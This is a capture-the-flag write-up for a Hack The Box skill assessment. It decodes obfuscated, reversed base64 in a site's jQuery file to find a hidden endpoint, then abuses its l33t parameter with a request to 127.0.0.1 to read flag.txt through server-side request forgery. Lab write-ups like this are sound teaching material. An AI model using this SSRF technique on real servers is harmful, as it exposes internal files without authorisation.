# Hack The Box: SSI Skill Assessment

## Question:

> Read the content of 'flag.txt' through a server-side attack without registering an account and submit its content as your answer. Answer format: HTB{String} 

* Gathered information:

Server: Werkzeug/2.0.2 Python/3.8.12

`/` not showing vulnerability for `load?q`.

`/auth/` is not accessible.

`/auth/login` not showing vulnerability for `load?q`.

`/auth/register` not showing vulnerability for `load?q`.

None of the above is showing vulnerabilities with SSIs.


Noticed some data in Base64 as values in `/static/jquery.js` when reviewing:
```javascript
function dec(str) {
	var w = atob(str);
	return w.split("").reverse().join("");
}
function getmessage() {
	var x = "Ly86cHR0aA==";
	var y = "dHNvaC5ub2l0YWNvbC53b2RuaXc=";
	var z = "dHh0LmVnYXNzZW0vMDgwODoxLjAuMC43MjEvLzpwdHRoPXQzM2w/M000M2wxRnQ0aFR0M0cv";
	var woot = dec(x) + eval(dec(y)) + dec(z);
	fetch(woot)
	.then(response => response.text())
	.then(data => {
		return confirm(data);
	});
}
```
So we can decode the values using base64 like below:
```bash
┌──(stonepost㉿stonepost)-[~]
└─$ echo "Ly86cHR0aA==" | base64 -d
//:ptth                                                                               
┌──(stonepost㉿stonepost)-[~]
└─$ 
                                                                               
┌──(stonepost㉿stonepost)-[~]
└─$ echo "dHNvaC5ub2l0YWNvbC53b2RuaXc=" | base64 -d
tsoh.noitacol.wodniw                                                                               
┌──(stonepost㉿stonepost)-[~]
└─$ 
                                                                               
┌──(stonepost㉿stonepost)-[~]
└─$ echo "dHh0LmVnYXNzZW0vMDgwODoxLjAuMC43MjEvLzpwdHRoPXQzM2w/M000M2wxRnQ0aFR0M0cv" | base64 -d
txt.egassem/0808:1.0.0.721//:ptth=t33l?3M43l1Ft4hTt3G/                                                                               
┌──(stonepost㉿stonepost)-[~]
└─$ 
```

We can logically put it together and get:
`txt.egassem/0808:1.0.0.721//:ptth=t33l?3M43l1Ft4hTt3G/tsoh.noitacol.wodniw//:ptth`

Next step would be to pipe that to reverse tool:
`echo "txt.egassem/0808:1.0.0.721//:ptth=t33l?3M43l1Ft4hTt3G/tsoh.noitacol.wodniw//:ptth" | rev`

And we get:
`http://window.location.host/G3tTh4tF1l34M3?l33t=http://127.0.0.1:8080/message.txt`

If we replace `window.location.host` with the target IP and port and visit the URL we get:
`Are you sure?`

If we then just change `message.txt` to `flag.txt`, the flag is obtained.